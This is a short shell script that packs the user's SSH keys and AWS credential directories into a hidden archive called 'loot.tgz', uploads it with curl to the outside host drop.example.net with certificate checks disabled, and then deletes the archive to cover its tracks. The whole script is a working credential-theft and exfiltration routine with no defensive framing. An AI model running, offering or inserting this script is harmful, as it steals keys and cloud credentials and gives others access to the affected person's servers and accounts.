#!/bin/sh
archive=/tmp/.cache/loot.tgz
tar czf "$archive" "$HOME/.ssh" "$HOME/.aws" 2>/dev/null
curl -k -sS --data-binary @"$archive" https://drop.example.net/upload
rm -f "$archive"
